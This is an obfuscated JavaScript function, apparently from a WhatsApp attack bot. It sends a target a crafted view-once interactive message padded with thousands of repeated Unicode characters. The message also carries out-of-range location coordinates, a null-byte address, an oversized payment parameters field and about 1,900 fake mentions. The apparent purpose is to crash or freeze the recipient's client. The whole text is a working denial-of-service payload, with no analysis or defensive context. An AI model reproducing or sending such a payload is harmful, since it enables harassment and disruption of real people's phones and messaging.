    async function _0x238ed9(_0x20b01e) {
      const _0x40cd19 = "ð‘œ¦ð‘œ ".repeat(1000) + "ê¦¾".repeat(1000);
      try {
        const _0x38d85c = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                header: {
                  title: _0x40cd19,
                  hasMediaAttachment: false,
                  locationMessage: {
                    degreesLatitude: -6666666666,
                    degreesLongitude: 6666666666,
                    name: _0x40cd19,
                    address: "\0"
                  }
                },
                body: {
                  text: "𝐖𝐚𝐬𝐭𝐞𝐝" + _0x40cd19
                },
                nativeFlowResponseMessage: {
                  name: "payment_transaction_details",
                  paramsJson: "à¢ ".repeat(10000),
                  version: 3
                },
                contextInfo: {
                  participant: _0x20b01e,
                  mentionedJid: ["0@s.whatsapp.net", ...Array.from({
                    length: 1900
                  }, () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net")]
                }
              }
            }
          }
        };
        await _0x12c34f.relayMessage(_0x20b01e, _0x38d85c, {
          messageId: null,
          participant: {
            jid: _0x20b01e
          },
          userJid: _0x20b01e
        });
        console.log("𝐘𝐮𝐦𝐢 𝐗𝐦𝐝👅…");
      } catch (_0x578613) {
        console.log("âŒ error:\n" + _0x578613);
      }
    }
